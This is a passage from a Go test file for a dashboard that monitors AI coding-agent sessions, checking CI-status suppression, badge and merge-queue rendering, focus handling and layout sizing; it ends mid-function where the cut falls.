			TmuxPane: "%12", HasPane: true,
		}},
		ExecEnabled: true,
		CSRFToken:   "tok",
	})
	// One per action group: session, pull request.
	if got := strings.Count(html, `data-branch="guessed"`); got != 2 {
		t.Errorf(`data-branch="guessed" appears %d times, want 2 (session, PR groups)`, got)
	}
	if strings.Contains(html, `data-branch=""`) {
		t.Error("an action group left data-branch empty despite a branch guess")
	}
	for _, want := range []string{
		`aria-label="rebase guessed: ask the agent to run /kitchen-sink:git-rebase"`,
		`aria-label="end guessed — dismiss this row from the dashboard"`,
	} {
		if !strings.Contains(html, want) {
			t.Errorf("missing accessible name using the branch guess: %s", want)
		}
	}
}

// Two smaller consequences of the focus restore living in unlock: collapsing an
// actions panel disarms it first, which can move focus ONTO a button inside the
// row we are about to hide.
func TestDashboardArmedConfirmFocusHousekeeping(t *testing.T) {
	html := renderDashboard(t, dashboardData{
		Agents:      []Agent{{SessionID: "s1", Branch: "feature", Status: statusWaiting}},
		ExecEnabled: true, PeekEnabled: true,
		CSRFToken: "tok",
	})
	for _, frag := range []string{
		// closeAct: focus is sampled AFTER the disarm and re-homed regardless of
		// what the caller asked for.
		"var hadFocus = !!(document.activeElement && row.contains(document.activeElement));",
		"if (focusBtn || hadFocus) btn.focus({ preventScroll: true });",
	} {
		if !strings.Contains(html, frag) {
			t.Errorf("missing: %s", frag)
		}
	}
	disarm := strings.Index(html, "if (window.__ckDisarm) window.__ckDisarm(row);")
	sample := strings.Index(html, "var hadFocus = !!(document.activeElement && row.contains(document.activeElement));")
	if disarm < 0 || sample < disarm {
		t.Error("closeAct samples focus before the disarm that can move it")
	}
	// The re-home has to be TOTAL: with no toggle button to go back to, focus
	// must still leave the row we just hid.
	if !strings.Contains(html, "} else if (hadFocus) {") ||
		!strings.Contains(html, "content.focus({ preventScroll: true });") {
		t.Error("closeAct can leave focus inside a hidden row when the toggle button is missing")
	}
	// #content is a <div>: without the programmatic tabindex the focus() above is
	// a NO-OP and focus stays inside the row that was just hidden — the exact
	// failure this fallback exists for. Pin the tabindex, and its order.
	tabAt := strings.Index(html, "content.setAttribute('tabindex', '-1');")
	focusAt := strings.Index(html, "content.focus({ preventScroll: true });")
	if tabAt < 0 || focusAt < tabAt {
		t.Error("closeAct focuses #content without first making the <div> focusable; the focus() is a no-op")
	}
}

func TestSuppressWatchedCI(t *testing.T) {
	now := time.Unix(1_700_000_000, 0)
	fresh := now.Add(-time.Minute).Unix()
	stale := now.Add(-10 * time.Minute).Unix()

	// agents/want are slices so a case can pass more than one row: a single-element
	// table can never catch a per-index mutation (agents[i] -> agents[0]).
	tests := []struct {
		name   string
		agents []Agent
		want   []string
	}{
		{"failing suppressed", []Agent{{LastCommand: "/poll-ci", LastCommandSince: fresh, CI: "failing"}}, []string{"pending"}},
		{"green suppressed", []Agent{{LastCommand: "/monitor-ci", LastCommandSince: fresh, CI: "green"}}, []string{"pending"}},
		{"soft-failing suppressed", []Agent{{LastCommand: "/poll-ci", LastCommandSince: fresh, CI: "soft-failing"}}, []string{"pending"}},
		{"window expired", []Agent{{LastCommand: "/poll-ci", LastCommandSince: stale, CI: "failing"}}, []string{"failing"}},
		{"boundary is exclusive", []Agent{{LastCommand: "/poll-ci", LastCommandSince: now.Unix() - ciWatchSecs, CI: "failing"}}, []string{"failing"}},
		{"boundary minus one suppresses", []Agent{{LastCommand: "/poll-ci", LastCommandSince: now.Unix() - ciWatchSecs + 1, CI: "failing"}}, []string{"pending"}},
		{"no command at all", []Agent{{LastCommand: "", LastCommandSince: 0, CI: "failing"}}, []string{"failing"}},
		{"near miss suffix", []Agent{{LastCommand: "/monitor-ci-nightly", LastCommandSince: fresh, CI: "failing"}}, []string{"failing"}},
		{"near miss poll-cirrus", []Agent{{LastCommand: "/poll-cirrus", LastCommandSince: fresh, CI: "failing"}}, []string{"failing"}},
		{"near miss namespaced poll-cirrus", []Agent{{LastCommand: "/kitchen-sink:poll-cirrus", LastCommandSince: fresh, CI: "failing"}}, []string{"failing"}},
		{"namespaced matches", []Agent{{LastCommand: "/kitchen-sink:poll-ci", LastCommandSince: fresh, CI: "failing"}}, []string{"pending"}},
		{"empty namespace matches", []Agent{{LastCommand: "/:poll-ci", LastCommandSince: fresh, CI: "failing"}}, []string{"pending"}},
		{"only the first colon is stripped", []Agent{{LastCommand: "/a:b:poll-ci", LastCommandSince: fresh, CI: "failing"}}, []string{"failing"}},
		{"no CI info stays empty", []Agent{{LastCommand: "/poll-ci", LastCommandSince: fresh, CI: ""}}, []string{""}},
		{"already pending stays pending", []Agent{{LastCommand: "/poll-ci", LastCommandSince: fresh, CI: "pending"}}, []string{"pending"}},
		{"future timestamp is not suppressed", []Agent{{LastCommand: "/poll-ci", LastCommandSince: now.Unix() + 3600, CI: "failing"}}, []string{"failing"}},
		{"colon without a leading slash", []Agent{{LastCommand: "kitchen-sink:poll-ci", LastCommandSince: fresh, CI: "failing"}}, []string{"failing"}},
		{"matching is case sensitive", []Agent{{LastCommand: "/Poll-CI", LastCommandSince: fresh, CI: "failing"}}, []string{"failing"}},
		{"suppresses the right row of several", []Agent{
			{LastCommand: "/code-review", LastCommandSince: fresh, CI: "failing"},
			{LastCommand: "/poll-ci", LastCommandSince: fresh, CI: "failing"},
		}, []string{"failing", "pending"}},
	}
	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			agents := append([]Agent(nil), tc.agents...)
			suppressWatchedCI(agents, now)
			if len(agents) != len(tc.want) {
				t.Fatalf("len(agents) = %d, want %d", len(agents), len(tc.want))
			}
			for i := range agents {
				if got := agents[i].CI; got != tc.want[i] {
					t.Errorf("agents[%d].CI = %q, want %q", i, got, tc.want[i])
				}
			}
		})
	}
}

// The suppression runs before demotePendingCI, so a suppressed alert row is also
// relaxed out of the alert band. That knock-on is the most consequential part of
// the change, so pin it end-to-end through buildDashboardData — which reads
// time.Now() internally, hence the real wall-clock offsets and pre-seeded cache.
func TestSuppressWatchedCI_Demotes(t *testing.T) {
	db, err := openDB(filepath.Join(t.TempDir(), "events.db"))
	if err != nil {
		t.Fatal(err)
	}
	defer db.Close()

	now := time.Now().UTC()
	cwd := "/w/fix-111"
	ins := func(mins int, etype, slash string) {
		insertEvent(db, Event{
			TS:        now.Add(time.Duration(-mins) * time.Minute).Format(time.RFC3339),
			SourceApp: "myapp", Branch: "fix-111", Cwd: cwd, SessionID: "s1",
			EventType: etype, SlashCommand: slash, PayloadJSON: "{}",
		})
	}
	ins(2, "UserPromptSubmit", "/poll-ci")
	ins(1, "Stop", "") // "waiting for you"

	// Pre-seed rather than shelling out to gh; `at` must be inside cwdTTL.
	ci := &cwdCache[ciResult]{m: map[string]cwdEntry[ciResult]{cwd: {val: ciResult{State: "failing"}, at: time.Now()}}}
	r := httptest.NewRequest(http.MethodGet, "/", nil)
	data, err := buildDashboardData(r, db, ci, &peekConfig{}, &actionConfig{})
	if err != nil {
		t.Fatal(err)
	}
	if len(data.Agents) != 1 {
		t.Fatalf("got %d agents, want 1", len(data.Agents))
	}
	a := data.Agents[0]
	if a.CI != "pending" {
		t.Errorf("CI = %q, want pending (suppressed by the fresh /poll-ci)", a.CI)
	}
	if a.Status != statusBackground || a.StatusRank != rankBackground {
		t.Errorf("suppressed alert row = %q rank %d, want %q rank %d", a.Status, a.StatusRank, statusBackground, rankBackground)
	}
}

// Suppression is per row, not per cwd: two sessions in the same worktree, only
// one of which ran a CI-watch command. (enrichCI is cwd-keyed and dedupes, so
// suppressing there would leak across both rows.)
func TestSuppressWatchedCI_RowIsolation(t *testing.T) {
	db, err := openDB(filepath.Join(t.TempDir(), "events.db"))
	if err != nil {
		t.Fatal(err)
	}
	defer db.Close()

	now := time.Now().UTC()
	cwd := "/w/fix-111"
	ins := func(mins int, sess, etype, slash string) {
		insertEvent(db, Event{
			TS:        now.Add(time.Duration(-mins) * time.Minute).Format(time.RFC3339),
			SourceApp: "myapp", Branch: "fix-111", Cwd: cwd, SessionID: sess,
			EventType: etype, SlashCommand: slash, PayloadJSON: "{}",
		})
	}
	ins(2, "watcher", "UserPromptSubmit", "/poll-ci")
	ins(1, "watcher", "Stop", "")
	ins(2, "other", "UserPromptSubmit", "/code-review")
	ins(1, "other", "Stop", "")

	ci := &cwdCache[ciResult]{m: map[string]cwdEntry[ciResult]{cwd: {val: ciResult{State: "failing", Fails: 2, Conflict: true, Draft: true}, at: time.Now()}}}
	r := httptest.NewRequest(http.MethodGet, "/", nil)
	data, err := buildDashboardData(r, db, ci, &peekConfig{}, &actionConfig{})
	if err != nil {
		t.Fatal(err)
	}
	byID := map[string]Agent{}
	for _, a := range data.Agents {
		byID[a.SessionID] = a
	}
	if got := byID["watcher"].CI; got != "pending" {
		t.Errorf("watcher CI = %q, want pending", got)
	}
	if got := byID["other"].CI; got != "failing" {
		t.Errorf("other CI = %q, want failing (same cwd, but it ran no CI-watch command)", got)
	}
	if o := byID["other"]; o.CIFails != 2 || !o.CIConflict || !o.CIDraft {
		t.Errorf("other CIFails/CIConflict/CIDraft = %d/%t/%t, want 2/true/true (copied by enrichCI)", o.CIFails, o.CIConflict, o.CIDraft)
	}
}

// The suppressed row renders the pending dot while an unsuppressed failing row
// in the same table keeps its red one. Rendered directly (getBody hardcodes
// newCICache(nil), so every row there renders "—").
func TestDashboardRendersSuppressedCIAsPending(t *testing.T) {
	html := renderDashboard(t, dashboardData{Agents: []Agent{
		{SessionID: "watcher", Branch: "fix-111", Status: statusBackground, CI: "pending"},
		{SessionID: "other", Branch: "fix-111", Status: statusWaiting, CI: "failing"},
	}})
	if !strings.Contains(html, `aria-label="CI pending"`) {
		t.Errorf("suppressed row should render the pending dot:\n%s", html)
	}
	if !strings.Contains(html, `aria-label="CI failing, `) {
		t.Errorf("the unsuppressed row must still render the failing dot:\n%s", html)
	}
}

// The soft-failing badge, the counts inside the green, red and orange badges
// (a green with every check skipped keeps the plain dot), and the conflict
// marker, which co-renders even with no CI state at all, and the draft and merged chips.
func TestDashboardRendersCIDetail(t *testing.T) {
	html := renderDashboard(t, dashboardData{Agents: []Agent{
		{SessionID: "red", Branch: "a", CI: "failing", CIFails: 3},
		{SessionID: "orange", Branch: "b", CI: "soft-failing", CIFails: 1, CIConflict: true},
		{SessionID: "none", Branch: "c", CIConflict: true},
		{SessionID: "green", Branch: "d", CI: "green", CIPasses: 7},
		{SessionID: "allskipped", Branch: "e", CI: "green"},
		{SessionID: "draft", Branch: "f", CI: "pending", CIDraft: true},
		{SessionID: "merged", Branch: "g", CIDone: "merged"},
	}})
	for _, want := range []string{
		`<span class="ci-main"><span class="cibadge fail" role="img" aria-label="CI failing, 3 failed" title="3 failed">3</span></span><span class="ci-marks"></span>`,
		`<td data-label="CI" class="ci soft-failing" data-passes="0"><span class="ci-main"><span class="cibadge soft" role="img" aria-label="non-required check failing, 1 failed" title="1 non-required failed">1</span></span><span class="ci-marks"><span role="img" aria-label="merge conflict with base" title="merge conflict with base">🔀</span></span></td>`,
		`<span role="img" aria-label="no CI">—</span></span><span class="ci-marks"><span role="img" aria-label="merge conflict with base" title="merge conflict with base">🔀</span></span>`,
		`<td data-label="CI" class="ci green" data-passes="7"><span class="ci-main"><span class="cibadge ok" role="img" aria-label="CI passing, 7 passed" title="7 passed">7</span>`,
		`<td data-label="CI" class="ci green" data-passes="0"><span class="ci-main"><span role="img" aria-label="CI passing">🟢</span></span><span class="ci-marks"></span></td>`,
		`<span role="img" aria-label="CI pending">🟡</span></span><span class="ci-marks"><span class="cibadge draft" role="img" aria-label="draft pull request" title="draft pull request">draft</span></span>`,
		`<span aria-hidden="true">—</span></span><span class="ci-marks"><span class="cibadge done" role="img" aria-label="pull request merged" title="pull request merged">merged</span></span>`,
	} {
		if !strings.Contains(html, want) {
			t.Errorf("missing %s in:\n%s", want, html)
		}
	}
	if n := strings.Count(html, `class="cibadge draft"`); n != 1 {
		t.Errorf("draft chip rendered %d times, want only on the draft row", n)
	}
}

// A change in fail count, pass count, conflict, draft, done or queue position alone must repaint.
// The overview's CI sort weighs a row by the passes its badge shows, so a row whose
// badge shows no pass count weighs 0 whatever passes it carries.
func TestCICellWeighsOnlyShownPasses(t *testing.T) {
	for _, a := range []Agent{
		{SessionID: "red", Branch: "h", CI: "failing", CIFails: 1, CIPasses: 9},
		{SessionID: "orange", Branch: "h", CI: "soft-failing", CIFails: 1, CIPasses: 9},
		{SessionID: "pending", Branch: "h", CI: "pending", CIPasses: 9},
		{SessionID: "queued", Branch: "h", CI: "green", CIPasses: 9, CIQueue: "queued", CIQueuePos: 2},
	} {
		html := renderDashboard(t, dashboardData{Agents: []Agent{a}})
		if !strings.Contains(html, `data-passes="0"`) || strings.Contains(html, `data-passes="9"`) {
			t.Errorf("%s: want its CI cell to weigh 0, not its 9 hidden passes, in:\n%s", a.SessionID, html)
		}
	}
}

func TestViewSignature_TracksCIDetail(t *testing.T) {
	base := dashboardData{Agents: []Agent{{SessionID: "s1", CI: "failing", CIFails: 1}}}
	more := dashboardData{Agents: []Agent{{SessionID: "s1", CI: "failing", CIFails: 2}}}
	conflict := dashboardData{Agents: []Agent{{SessionID: "s1", CI: "failing", CIFails: 1, CIConflict: true}}}
	passes := dashboardData{Agents: []Agent{{SessionID: "s1", CI: "failing", CIFails: 1, CIPasses: 4}}}
	if viewSignature(base) == viewSignature(more) {
		t.Error("signature unchanged when the fail count changed")
	}
	if viewSignature(base) == viewSignature(passes) {
		t.Error("signature unchanged when the pass count changed")
	}
	if viewSignature(base) == viewSignature(conflict) {
		t.Error("signature unchanged when a conflict appeared")
	}
	if viewSignature(base) == viewSignature(dashboardData{Agents: []Agent{{SessionID: "s1", CI: "failing", CIFails: 1, CIDraft: true}}}) {
		t.Error("signature unchanged when the PR became a draft")
	}
	if viewSignature(dashboardData{Agents: []Agent{{SessionID: "s1", CIDone: "closed"}}}) == viewSignature(dashboardData{Agents: []Agent{{SessionID: "s1", CIDone: "merged"}}}) {
		t.Error("signature unchanged when the PR went from closed to merged")
	}
	if viewSignature(base) == viewSignature(dashboardData{Agents: []Agent{{SessionID: "s1", CI: "failing", CIFails: 1, CIQueue: "queued"}}}) {
		t.Error("signature unchanged when the PR joined the merge queue")
	}
	queued := dashboardData{Agents: []Agent{{SessionID: "s1", CI: "green", CIQueue: "queued", CIQueuePos: 2}}}
	if viewSignature(queued) == viewSignature(dashboardData{Agents: []Agent{{SessionID: "s1", CI: "green", CIQueue: "queued", CIQueuePos: 1}}}) {
		t.Error("signature unchanged when the merge-queue position changed")
	}
	if viewSignature(queued) == viewSignature(dashboardData{Agents: []Agent{{SessionID: "s1", CI: "green", CIQueue: "queued", CIQueuePos: 2, CIQueueStuck: true}}}) {
		t.Error("signature unchanged when the queue entry went stuck")
	}
	if viewSignature(base) == viewSignature(dashboardData{Agents: []Agent{{SessionID: "s1", CI: "failing", CIFails: 1, CIQueueReason: "merge conflict"}}}) {
		t.Error("signature unchanged when the queue removal reason changed")
	}
}

// statusRanks pairs every status with the rank deriveStatus or the server layer gives it.
var statusRanks = map[string]int{
	statusWaiting: 0, statusNeedsYou: 1, statusApproval: 1, statusInput: 1,
	statusBackground: rankBackground, statusSubagents: rankBackground, statusWorking: 5,
	statusIdle: 6, statusEnded: 9, statusBlocked: rankBackground,
}

// Any merge-queue row folds whatever its status, and none of them alerts once demoted (#219).
func TestSplitQueued(t *testing.T) {
	now := time.Unix(100_000, 0)
	for status, rank := range statusRanks {
		for _, q := range []string{"queued", "queue-failing"} {
			agents := []Agent{{SessionID: "s", Status: status, StatusRank: rank, CIQueue: q}}
			roster, queued := splitQueued(agents, now)
			demotePendingCI(agents)
			if len(roster) != 0 || len(queued) != 1 {
				t.Errorf("%s %s: roster=%d queued=%d, want it folded", q, status, len(roster), len(queued))
				continue
			}
			if queued[0].StatusRank <= 1 {
				t.Errorf("%s %s: still alerts as %q rank %d", q, status, queued[0].Status, queued[0].StatusRank)
			}
		}
		for _, a := range []Agent{{Status: status}, {Status: status, CI: "ejected"}} {
			if roster, queued := splitQueued([]Agent{a}, now); len(roster) != 1 || len(queued) != 0 {
				t.Errorf("CI %q %s: roster=%d queued=%d, want it kept on the roster", a.CI, status, len(roster), len(queued))
			}
		}
	}
}

// A stalled entry still folds, marked stuck for its pill, and does not alert.
func TestSplitQueued_Stuck(t *testing.T) {
	now := time.Unix(100_000, 0)
	t0 := now.Unix()
	cases := []struct {
		name  string
		a     Agent
		stuck bool
	}{
		{"ETA ahead", Agent{CIQueueETA: t0 + 60}, false},
		{"ETA just reached", Agent{CIQueueETA: t0 - queueOverdueSecs}, false},
		{"ETA overdue", Agent{CIQueueETA: t0 - queueOverdueSecs - 1}, true},
		{"no ETA, recently queued", Agent{CIQueueSince: t0 - queueStaleSecs}, false},
		{"no ETA, queued too long", Agent{CIQueueSince: t0 - queueStaleSecs - 1}, true},
	}
	for _, c := range cases {
		c.a.CIQueue, c.a.Status, c.a.StatusRank = "queued", statusWaiting, 0
		agents := []Agent{c.a}
		roster, queued := splitQueued(agents, now)
		demotePendingCI(agents)
		if len(roster) != 0 || len(queued) != 1 || queued[0].CIQueueStuck != c.stuck || queued[0].StatusRank <= 1 {
			t.Errorf("%s: roster=%+v queued=%+v, want folded, stuck=%v, not alerting", c.name, roster, queued, c.stuck)
		}
	}
}

// A queued agent waiting on its own background shell (fix-1301) folds and stays quiet (#219).
func TestSplitQueued_WaitingOnShell(t *testing.T) {
	db, err := openDB(filepath.Join(t.TempDir(), "events.db"))
	if err != nil {
		t.Fatal(err)
	}
	defer db.Close()
	now := time.Now().UTC()
	at := func(mins int) string { return now.Add(time.Duration(-mins) * time.Minute).Format(time.RFC3339) }
	ins := func(ts, etype, tool, payload string) {
		insertEvent(db, Event{TS: ts, SourceApp: "myapp", Branch: "fix-1301", SessionID: "s", EventType: etype, ToolName: tool, PayloadJSON: payload})
	}
	ins(at(3), "PostToolUse", "Bash", `{"background_task_id":"bjji7f6yz"}`)
	ins(at(2), "Stop", "", "{}")
	ins(at(1), "Notification", "", `{"notification_type":"idle_prompt"}`)
	agents, err := agentRoster(db, 16*time.Hour, 0, now)
	if err != nil {
		t.Fatal(err)
	}
	if len(agents) != 1 || agents[0].Status != statusSubagents {
		t.Fatalf("agents = %+v, want one %q row", agents, statusSubagents)
	}
	agents[0].CIQueue = "queued"
	roster, queued := splitQueued(agents, now)
	demotePendingCI(agents)
	if len(roster) != 0 || len(queued) != 1 || queued[0].StatusRank <= 1 {
		t.Errorf("roster=%+v queued=%+v, want it folded and not alerting", roster, queued)
	}
}

// applyBlocks runs first and rewrites waiting for you to blocked; a queued blocked row must still fold (#195).
func TestSplitQueued_BlockedFolds(t *testing.T) {
	now := time.Unix(100_000, 0)
	agents := []Agent{
		{SessionID: "blocked", CIQueue: "queued", Status: statusWaiting},
		{SessionID: "blocker", Status: statusWorking},
	}
	applyBlocks(agents, []Block{{Blocked: "blocked", Blocker: "blocker"}})
	roster, queued := splitQueued(agents, now)
	if len(roster) != 1 || roster[0].SessionID != "blocker" || len(queued) != 1 || queued[0].Status != statusBlocked {
		t.Errorf("roster = %+v, queued = %+v; want the blocked row folded into the queue", roster, queued)
	}
}

// The fold ignores status, and the demotion after it reaches both halves.
func TestSplitQueued_DemotionReachesBothHalves(t *testing.T) {
	now := time.Unix(100_000, 0)
	agents := []Agent{
		{SessionID: "needs", CIQueue: "queued", Status: statusNeedsYou, StatusRank: 1},
		{SessionID: "waiting", CIQueue: "queued", Status: statusWaiting},
		{SessionID: "pending", CI: "pending", Status: statusWaiting},
		{SessionID: "working", Status: statusWorking, StatusRank: 5},
	}
	roster, queued := splitQueued(agents, now)
	demotePendingCI(agents)
	if len(roster) != 2 || roster[0].SessionID != "pending" || roster[1].SessionID != "working" || roster[0].Status != statusBackground {
		t.Errorf("roster = %+v, want pending (demoted) then working", roster)
	}
	if len(queued) != 2 || queued[0].SessionID != "needs" || queued[1].SessionID != "waiting" || queued[0].Status != statusBackground || queued[1].Status != statusBackground {
		t.Errorf("queued = %+v, want needs then waiting, both demoted", queued)
	}
}

// Queued rows run earliest ETA first, rows without one last; the roster keeps its order.
func TestSplitQueued_OrdersByETA(t *testing.T) {
	now := time.Unix(100_000, 0)
	t0 := now.Unix()
	agents := []Agent{
		{SessionID: "none", CIQueue: "queued", Status: statusIdle, CIQueueSince: t0},
		{SessionID: "late", CIQueue: "queued", Status: statusIdle, CIQueueETA: t0 + 600},
		{SessionID: "roster", Status: statusWorking},
		{SessionID: "soon", CIQueue: "queued", Status: statusIdle, CIQueueETA: t0 + 60},
	}
	roster, queued := splitQueued(agents, now)
	var got []string
	for _, a := range queued {
		got = append(got, a.SessionID)
	}
	if strings.Join(got, ",") != "soon,late,none" || len(roster) != 1 || roster[0].SessionID != "roster" {
		t.Errorf("queued = %v, roster = %+v; want soon,late,none and roster", got, roster)
	}
}

func TestQueueNextETA(t *testing.T) {
	now := time.Date(2026, 1, 2, 9, 5, 0, 0, time.Local)
	for _, tc := range []struct {
		name   string
		queued []Agent
		want   string
	}{
		{"earliest wins", []Agent{{CIQueueETA: now.Unix() + 3600}, {}, {CIQueueETA: now.Unix() + 300}}, "in ~5m"},
		{"already due", []Agent{{CIQueueETA: now.Unix() - 60}}, "now"},
		{"stuck skipped", []Agent{{CIQueueETA: now.Unix() - 3600, CIQueueStuck: true}, {CIQueueETA: now.Unix() + 300}}, "in ~5m"},
		{"only stuck", []Agent{{CIQueueETA: now.Unix() - 3600, CIQueueStuck: true}}, ""},
		{"no ETA", []Agent{{}}, ""},
	} {
		if got := queueNextETA(tc.queued, now); got != tc.want {
			t.Errorf("%s: queueNextETA = %q, want %q", tc.name, got, tc.want)
		}
	}
	// ETAs are whole seconds but now is not: under a second left is "now", not "in ~0s".
	if got := queueNextETA([]Agent{{CIQueueETA: now.Unix() + 1}}, now.Add(500*time.Millisecond)); got != "now" {
		t.Errorf("sub-second remainder: queueNextETA = %q, want %q", got, "now")
	}
}

// A row moving between the roster and the merge-queue section must repaint.
func TestViewSignature_TracksQueueSection(t *testing.T) {
	a := Agent{SessionID: "s1", CI: "green", CIQueue: "queued", CIQueuePos: 1}
	if viewSignature(dashboardData{Agents: []Agent{a}}) == viewSignature(dashboardData{QueuedAgents: []Agent{a}}) {
		t.Error("signature unchanged when a row moved into the merge-queue section")
	}
	now := time.Unix(1_700_000_000, 0)
	a.CIQueueETA = now.Unix() + 300
	q := dashboardData{QueuedAgents: []Agent{a}, QueueNextETA: queueNextETA([]Agent{a}, now)}
	sig := viewSignature(q)
	q.QueueNextETA = queueNextETA([]Agent{a}, now.Add(time.Minute))
	if viewSignature(q) == sig {
		t.Error("signature unchanged when the next-merge countdown ticked")
	}
	l := ledgerRow{Agent: a}
	if viewSignature(dashboardData{LedgerRows: []ledgerRow{l}}) == viewSignature(dashboardData{QueuedAgents: []Agent{a}}) {
		t.Error("signature unchanged when a row moved into the ledger")
	}
	sig = viewSignature(dashboardData{LedgerRows: []ledgerRow{l}})
	l.Final = "merged"
	if viewSignature(dashboardData{LedgerRows: []ledgerRow{l}}) == sig {
		t.Error("signature unchanged when a ledger row's PR merged")
	}
}

// The merge-queue section renders only when a row is queued, with its count and next ETA.
func TestDashboardRendersQueueSection(t *testing.T) {
	if html := renderDashboard(t, dashboardData{}); strings.Contains(html, `id="ck-mq"`) {
		t.Error("merge-queue section rendered with no queued rows")
	}
	html := renderDashboard(t, dashboardData{QueuedAgents: []Agent{{SessionID: "q", Branch: "b", CIQueue: "queued", CIQueuePos: 1}}, QueueNextETA: "in ~5m"})
	if !strings.Contains(html, "Merge queue (1) · next merge in ~5m") {
		t.Errorf("merge-queue summary missing count or ETA:\n%s", html)
	}
}

// The section's queue pill keeps its colours: red for queue-failing, amber plus a text marker when stuck.
func TestDashboardRendersQueuePill(t *testing.T) {
	html := renderDashboard(t, dashboardData{QueuedAgents: []Agent{
		{SessionID: "stuck", Branch: "a", CIQueue: "queued", CIQueuePos: 1, CIQueueStuck: true, CIQueueLabel: "merge queue position 1"},
		{SessionID: "failing", Branch: "b", CIQueue: "queue-failing", CIQueuePos: 2, CIQueueLabel: "merge queue position 2, failing"},
		{SessionID: "plain", Branch: "c", CIQueue: "queued", CIQueuePos: 3, CIQueueLabel: "merge queue position 3"},
		{SessionID: "failing-stuck", Branch: "d", CIQueue: "queue-failing", CIQueuePos: 4, CIQueueStuck: true, CIQueueLabel: "merge queue position 4, failing"},
	}})
	for want, n := range map[string]int{
		`class="cibadge queue stuck"`:             1,
		`class="cibadge queue failing"`:           1,
		`class="cibadge queue failing stuck"`:     1, // failing before stuck
		`class="cibadge queue"`:                   1, // the plain row: neither class
		`likely stalled · merge queue position 1`: 1,
		`likely stalled`:                          2, // only the stuck rows
	} {
		if got := strings.Count(html, want); got != n {
			t.Errorf("%s rendered %d times, want %d in:\n%s", want, got, n, html)
		}
	}
}

// The ejected badge carries GitHub's reason.
func TestDashboardRendersMergeQueue(t *testing.T) {
	html := renderDashboard(t, dashboardData{Agents: []Agent{
		{SessionID: "ejected", Branch: "a", CI: "ejected", CIQueueReason: "merge conflict"},
		{SessionID: "ejected-bare", Branch: "c", CI: "ejected"},
	}})
	for _, want := range []string{
		`<td data-label="CI" class="ci ejected" data-passes="0"><span class="ci-main"><span class="cibadge fail" role="img" aria-label="removed from merge queue: merge conflict" title="removed from merge queue: merge conflict">⏏</span></span><span class="ci-marks"></span></td>`,
		`<span class="cibadge fail" role="img" aria-label="removed from merge queue" title="removed from merge queue">⏏</span></span><span class="ci-marks"></span></td>`,
	} {
		if !strings.Contains(html, want) {
			t.Errorf("missing %s in:\n%s", want, html)
		}
	}
}

// enrichCI fills the queue fields and label only for a queued PR, so no other row gets a "position 0" pill label.
func TestEnrichCIQueueFields(t *testing.T) {
	now := time.Date(2026, 10, 18, 12, 0, 0, 0, time.Local)
	queued := ciResult{State: "green", Queue: "queued", QueuePos: 2, QueueETA: now.Add(30 * time.Minute), QueueSince: now.Add(-5 * time.Minute)}
	ci := &cwdCache[ciResult]{m: map[string]cwdEntry[ciResult]{
		"/q": {val: queued, at: now},
		"/g": {val: ciResult{State: "green"}, at: now},
	}}
	agents := []Agent{{SessionID: "q", Cwd: "/q"}, {SessionID: "g", Cwd: "/g"}}
	enrichCI(agents, nil, ci, now)
	if q := agents[0]; q.CIQueuePos != 2 || q.CIQueueETA != queued.QueueETA.Unix() || q.CIQueueSince != queued.QueueSince.Unix() || q.CIQueueLabel != queueLabel(queued, now) || q.CIQueueLabel == "" {
		t.Errorf("queued agent = %+v", q)
	}
	if g := agents[1]; g.CIQueuePos != 0 || g.CIQueueETA != 0 || g.CIQueueSince != 0 || g.CIQueueLabel != "" {
		t.Errorf("non-queued agent = %+v", g)
	}
}

// Each label clause drops out when GitHub left its field null.
func TestQueueLabel(t *testing.T) {
	now := time.Date(2026, 10, 18, 12, 0, 0, 0, time.Local)
	for _, tc := range []struct {
		r    ciResult
		want string
	}{
		{ciResult{Queue: "queued", QueuePos: 2, QueueETA: now.Add(152 * time.Minute), QueueSince: now.Add(-12 * time.Minute)}, "merge queue position 2 · merge expected in ~2h · queued 12m ago"},
		{ciResult{Queue: "queue-failing", QueuePos: 1, QueueSince: now.Add(-90 * time.Second)}, "merge queue position 1, failing · queued 1m ago"},
		{ciResult{Queue: "queued", QueuePos: 3}, "merge queue position 3"},
	} {
		if got := queueLabel(tc.r, now); got != tc.want {
			t.Errorf("queueLabel(%+v) = %q, want %q", tc.r, got, tc.want)
		}
	}
}

// The CI column is sized by the most-marked row: a conflict and a draft or done
// marker each take a slot, and the table carries the count as its ci-mN class.
func TestCIMarkSlots(t *testing.T) {
	for _, tc := range []struct {
		name   string
		agents []Agent
		want   int
	}{
		{"empty board", nil, 0},
		{"no markers", []Agent{{CI: "failing", CIFails: 12}, {CI: "ejected"}}, 0},
		{"conflict", []Agent{{}, {CIConflict: true}}, 1},
		{"draft", []Agent{{CI: "green", CIDraft: true}}, 1},
		{"merged", []Agent{{CIDone: "merged"}}, 1},
		{"split across rows", []Agent{{CIConflict: true}, {CIDone: "closed"}}, 1},
		{"conflict and draft on one row", []Agent{{CIConflict: true, CIDraft: true}}, 2},
	} {
		if got := ciMarkSlots(tc.agents); got != tc.want {
			t.Errorf("%s: ciMarkSlots = %d, want %d", tc.name, got, tc.want)
		}
	}
	html := renderDashboard(t, dashboardData{Agents: []Agent{{SessionID: "s", CIConflict: true, CIDraft: true}}})
	if !strings.Contains(html, `<table class="roster ci-m2"`) {
		t.Errorf("roster table should carry ci-m2:\n%s", html)
	}
}

// The session column's reserve fits the longest name across the roster and the
// ledger, plus one ch of slack, capped so one runaway name can't widen it unbounded.
func TestSessionCh(t *testing.T) {
	for _, tc := range []struct {
		name   string
		agents []Agent
		ledger []ledgerRow
		want   int
	}{
		{"empty", nil, nil, 1},
		{"longest in agents", []Agent{{TmuxSession: "abc"}, {TmuxSession: "abcdef"}}, []ledgerRow{{Agent: Agent{TmuxSession: "ab"}}}, 7},
		{"longest in ledger", []Agent{{TmuxSession: "abc"}}, []ledgerRow{{Agent: Agent{TmuxSession: "abcdefghij"}}}, 11},
		{"capped", []Agent{{TmuxSession: strings.Repeat("x", 100)}}, nil, 60},
		{"counts runes, not bytes", []Agent{{TmuxSession: "ééé"}}, nil, 4},
	} {
		if got := sessionCh(tc.agents, tc.ledger); got != tc.want {
			t.Errorf("%s: sessionCh = %d, want %d", tc.name, got, tc.want)
		}
	}
}

// A long name on a ledger-only row still widens the merge-queue table: the
// template must pass .LedgerRows, not just .QueuedAgents, to sessionCh.
func TestContentTemplate_LedgerSessionWidth(t *testing.T) {
	ledger := []ledgerRow{{Agent: Agent{SessionID: "l", Branch: "fix-1", TmuxSession: strings.Repeat("s", 30)}, Final: "merged"}}
	var buf bytes.Buffer
